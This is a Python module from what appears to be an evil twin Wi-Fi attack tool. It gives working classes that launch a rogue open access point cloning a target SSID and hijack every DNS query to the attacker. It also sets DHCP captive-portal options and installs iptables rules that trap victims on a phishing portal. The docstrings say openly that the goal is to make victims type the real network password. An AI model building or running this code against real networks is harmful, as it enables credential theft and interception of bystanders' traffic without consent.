"""
services.py — Long-running subprocess daemons for the evil twin AP.

  - ManagedService : abstract base that handles config file, subprocess
    lifecycle, log-line reader thread, and context-manager semantics.
  - HostapdService : runs hostapd to operate the rogue access point.
  - DnsmasqService : runs dnsmasq for DHCP + DNS-hijack (every name resolves
    to the AP itself, prepping the captive portal in Phase 6).

The two services are deliberately independent — neither knows about the other.
EvilTwin (in scanner.py) composes them.
"""

import logging
import subprocess
import threading
import time
from abc import ABC, abstractmethod
from typing import Callable, Optional

log = logging.getLogger("scanner")


class ManagedService(ABC):
    """Subprocess daemon with a generated config file and a log reader thread.

    Subclasses define:
      - config_path     : where to write the daemon's config
      - _build_config() : the config file contents
      - _build_command(): argv list for subprocess.Popen
      - (optional) _on_log_line(line) to react to output
      - (optional) _pre_start() / _post_stop() for resource setup/teardown
    """

    # Grace period after spawn before we check the process didn't crash.
    # Daemons that fail config validation tend to die within ~1s; 2s gives margin.
    STARTUP_GRACE_SEC = 2.0

    def __init__(self):
        self._process: Optional[subprocess.Popen] = None
        self._reader_thread: Optional[threading.Thread] = None
        self._stop_reader = threading.Event()

    # --- subclass hooks --------------------------------------------------------

    @property
    @abstractmethod
    def config_path(self) -> str:
        """Filesystem path where the generated config is written."""

    @abstractmethod
    def _build_config(self) -> str:
        """Return the full text of the config file."""

    @abstractmethod
    def _build_command(self, config_path: str) -> list:
        """Return the argv list to launch the daemon."""

    def _pre_start(self) -> None:
        """Hook: any setup needed before launching the subprocess."""

    def _post_stop(self) -> None:
        """Hook: cleanup after the subprocess has stopped."""

    def _on_log_line(self, line: str) -> None:
        """Hook: react to each line of subprocess output. Default just logs it."""
        log.debug(f"{self.__class__.__name__}: {line}")

    # --- lifecycle -------------------------------------------------------------

    def start(self) -> bool:
        # Materialise the config file.
        with open(self.config_path, "w") as f:
            f.write(self._build_config())
        log.debug(f"wrote config: {self.config_path}")

        try:
            self._pre_start()
        except Exception as e:
            log.error(f"{self.__class__.__name__} pre-start failed: {e}")
            self._post_stop()
            return False

        cmd = self._build_command(self.config_path)
        log.debug(f"starting: {' '.join(cmd)}")
        try:
            # stderr->stdout so we have a single stream to read line by line.
            self._process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1,  # line-buffered so we see output as it's produced
            )
        except FileNotFoundError:
            log.error(f"'{cmd[0]}' not found — install it (e.g. apt install {cmd[0]})")
            self._post_stop()
            return False
        except OSError as e:
            log.error(f"failed to start {cmd[0]}: {e}")
            self._post_stop()
            return False

        # Reader thread pulls the daemon's output line-by-line and passes each to
        # _on_log_line. Daemon=True so it doesn't hold the process open at exit.
        self._stop_reader.clear()
        self._reader_thread = threading.Thread(target=self._read_loop, daemon=True)
        self._reader_thread.start()

        # If the daemon dies during the grace window, treat it as a startup failure.
        time.sleep(self.STARTUP_GRACE_SEC)
        if self._process.poll() is not None:
            rc = self._process.returncode
            log.error(f"{cmd[0]} exited immediately (rc={rc})")
            self.stop()
            return False
        return True

    def stop(self) -> None:
        self._stop_reader.set()
        if self._process and self._process.poll() is None:
            log.debug(f"stopping {self.__class__.__name__}")
            self._process.terminate()
            try:
                self._process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self._process.kill()
                self._process.wait(timeout=5)
        self._process = None
        self._reader_thread = None
        self._post_stop()

    def _read_loop(self) -> None:
        if not self._process or not self._process.stdout:
            return
        # Iterating over a Popen.stdout gives us lines as they're produced.
        # When the process exits and the pipe closes, iteration ends naturally.
        for line in self._process.stdout:
            if self._stop_reader.is_set():
                break
            line = line.rstrip("\n")
            if line:
                self._on_log_line(line)

    def __enter__(self) -> "ManagedService":
        if not self.start():
            raise RuntimeError(f"Failed to start {self.__class__.__name__}")
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.stop()


class HostapdService(ManagedService):
    """Runs hostapd to broadcast the evil twin AP.

    Clones the target SSID + channel as Open (no password) — the entire point
    of the captive-portal flow is to get the victim to type the *real* network
    password into our portal, so the twin must be join-able without credentials.
    """

    CONFIG_PATH = "/tmp/evil_twin_hostapd.conf"

    def __init__(
        self,
        interface: str,
        ssid: str,
        channel: str,
        on_client_event: Optional[Callable[[str, str], None]] = None,
    ):
        super().__init__()
        self.interface = interface
        self.ssid = ssid
        self._raw_channel = channel
        self.channel = self._parse_channel(channel)
        # Callback for AP-STA-CONNECTED / AP-STA-DISCONNECTED events.
        self.on_client_event = on_client_event

    @staticmethod
    def _parse_channel(channel) -> Optional[int]:
        try:
            parsed = int(channel)
        except (TypeError, ValueError):
            return None
        return parsed if parsed > 0 else None

    def start(self) -> bool:
        if self.channel is None:
            log.error(f"Cannot start hostapd: invalid channel {self._raw_channel!r}")
            return False
        return super().start()

    @property
    def config_path(self) -> str:
        return self.CONFIG_PATH

    def _build_config(self) -> str:
        # hw_mode=g => 2.4 GHz 802.11g. (Use 'a' for 5 GHz channels 36+.)
        # auth_algs=1 => Open System auth (no shared key — Open network).
        # ignore_broadcast_ssid=0 => beacon the SSID openly (we want victims to see us).
        return (
            f"interface={self.interface}\n"
            f"driver=nl80211\n"
            f"ssid={self.ssid}\n"
            f"hw_mode=g\n"
            f"channel={self.channel}\n"
            f"auth_algs=1\n"
            f"ignore_broadcast_ssid=0\n"
        )

    def _build_command(self, config_path: str) -> list:
        return ["hostapd", config_path]

    def _on_log_line(self, line: str) -> None:
        log.debug(f"hostapd: {line}")
        if self.on_client_event is None:
            return
        # hostapd prints lines like "wlan0: AP-STA-CONNECTED 12:34:56:78:9a:bc"
        if "AP-STA-CONNECTED" in line:
            mac = line.split()[-1].lower()
            self.on_client_event("connected", mac)
        elif "AP-STA-DISCONNECTED" in line:
            mac = line.split()[-1].lower()
            self.on_client_event("disconnected", mac)


class DnsmasqService(ManagedService):
    """Runs dnsmasq for DHCP (so clients get an IP) and DNS (hijacked to us).

    address=/#/<AP_IP> tells dnsmasq to answer EVERY DNS query with our IP,
    which is what makes the captive portal work — wherever the victim browses,
    they hit our server.
    """

    CONFIG_PATH = "/tmp/evil_twin_dnsmasq.conf"
    AP_IP = "192.168.50.1"
    DHCP_RANGE = "192.168.50.10,192.168.50.100,12h"

    def __init__(self, interface: str):
        super().__init__()
        self.interface = interface

    @property
    def config_path(self) -> str:
        return self.CONFIG_PATH

    def _build_config(self) -> str:
        # bind-interfaces makes dnsmasq listen ONLY on the AP iface,
        # so it doesn't fight systemd-resolved on the loopback.
        # dhcp-option=3 = default gateway. dhcp-option=6 = DNS server.
        # dhcp-option=114 = captive portal URL (RFC 8910). Android 11+, iOS 14+
        # and Windows 11 read this directly and pop the sign-in browser
        # without having to detect the portal via HTTP probes.
        # Both point at us so all traffic comes through.
        return (
            f"interface={self.interface}\n"
            f"bind-interfaces\n"
            f"dhcp-range={self.DHCP_RANGE}\n"
            f"dhcp-option=3,{self.AP_IP}\n"
            f"dhcp-option=6,{self.AP_IP}\n"
            f"dhcp-option=114,http://{self.AP_IP}/login\n"
            f"address=/#/{self.AP_IP}\n"
            f"log-queries\n"
            f"log-dhcp\n"
        )

    def _build_command(self, config_path: str) -> list:
        # -C <file> uses our config (don't merge with /etc/dnsmasq.conf).
        # -d keeps dnsmasq in the foreground so we can read its stdout.
        return ["dnsmasq", "-C", config_path, "-d"]

    def _pre_start(self) -> None:
        # Give the AP interface a fixed IP before dnsmasq tries to bind.
        # flush first so we don't stack IPs across runs.
        self._run_ip(["addr", "flush", "dev", self.interface])
        self._run_ip(["addr", "add", f"{self.AP_IP}/24", "dev", self.interface])

    def _post_stop(self) -> None:
        # Remove the IP we assigned so the iface is clean for the next phase.
        try:
            self._run_ip(["addr", "flush", "dev", self.interface], check=False)
        except FileNotFoundError as e:
            log.debug(f"ip cleanup unavailable: {e}")

    def _run_ip(self, args: list, check: bool = True) -> int:
        cmd = ["ip"] + args
        log.debug(f"$ {' '.join(cmd)}")
        try:
            result = subprocess.run(cmd, capture_output=True, text=True)
        except FileNotFoundError:
            if check:
                raise
            return 127
        if result.stdout.strip():
            log.debug(f"stdout: {result.stdout.strip()}")
        if result.stderr.strip():
            log.debug(f"stderr: {result.stderr.strip()}")
        if check and result.returncode != 0:
            detail = result.stderr.strip() or f"exit code {result.returncode}"
            raise RuntimeError(f"{' '.join(cmd)} failed: {detail}")
        return result.returncode


class TrafficRedirect:
    """iptables glue that funnels client traffic into the captive portal.

    Three rules go in at start() and come back out at stop():

      1. DNAT  : ANY tcp port-80 traffic on the AP iface gets rewritten so it
                 lands on the captive portal at the gateway IP. This catches
                 victims whose browsers bypass our dnsmasq (Chrome with DoH,
                 Samsung's Private DNS, etc.) — even if their DNS resolves
                 google.com to 142.250.x.x, the TCP connection still ends up
                 at our portal.

      2. DROP  : tcp port-443 forwarding is blocked. HTTPS connection attempts
                 from the client fail outright, which is what trips the OS's
                 "no internet → must be a captive portal" heuristic that pops
                 the sign-in browser.

      3. DROP  : a catch-all FORWARD drop, so victims have no way out at all.
                 Combined with rule 2, the OS quickly concludes the network is
                 captive and shows the popup automatically.

    Used as a context manager so the rules are guaranteed to come back out
    even if EvilTwin crashes mid-attack.
    """

    def __init__(self, interface: str, gateway_ip: str):
        self.interface = interface
        self.gateway_ip = gateway_ip
        # Track every successfully-added rule so stop() can reverse them
        # exactly. We store the (table, chain, args) tuple so we can issue
        # the matching -D form later.
        self._added_rules: list = []

    def _push(self, table: str, chain: str, *args: str) -> None:
        """Append a rule and remember it for teardown. Logs but doesn't raise."""
        cmd = ["iptables", "-t", table, "-A", chain, *args]
        log.debug(f"$ {' '.join(cmd)}")
        try:
            result = subprocess.run(cmd, capture_output=True, text=True)
        except FileNotFoundError:
            log.warning("iptables not installed — captive portal redirect disabled.")
            return
        if result.returncode != 0:
            log.warning(f"iptables append failed: {result.stderr.strip()}")
            return
        self._added_rules.append((table, chain, list(args)))

    def start(self) -> None:
        log.info(f"Installing captive-portal iptables rules on {self.interface}...")
        gw = self.gateway_ip
        iface = self.interface
        # 1. DNAT — rewrites any port-80 destination on the AP iface to our IP.
        self._push("nat", "PREROUTING",
                   "-i", iface, "-p", "tcp", "--dport", "80",
                   "-j", "DNAT", "--to-destination", f"{gw}:80")
        # 2. DROP — port-443 dies so HTTPS fails fast (captive-portal heuristic).
        self._push("filter", "FORWARD",
                   "-i", iface, "-p", "tcp", "--dport", "443", "-j", "DROP")
        # 3. DROP — catch-all so nothing else leaves the AP iface either.
        self._push("filter", "FORWARD", "-i", iface, "-j", "DROP")

    def stop(self) -> None:
        """Reverse every rule we successfully added, in reverse order."""
        for table, chain, args in reversed(self._added_rules):
            cmd = ["iptables", "-t", table, "-D", chain, *args]
            subprocess.run(cmd, capture_output=True, text=True)
        self._added_rules.clear()
        log.debug("iptables redirect rules removed")

    def __enter__(self) -> "TrafficRedirect":
        self.start()
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.stop()
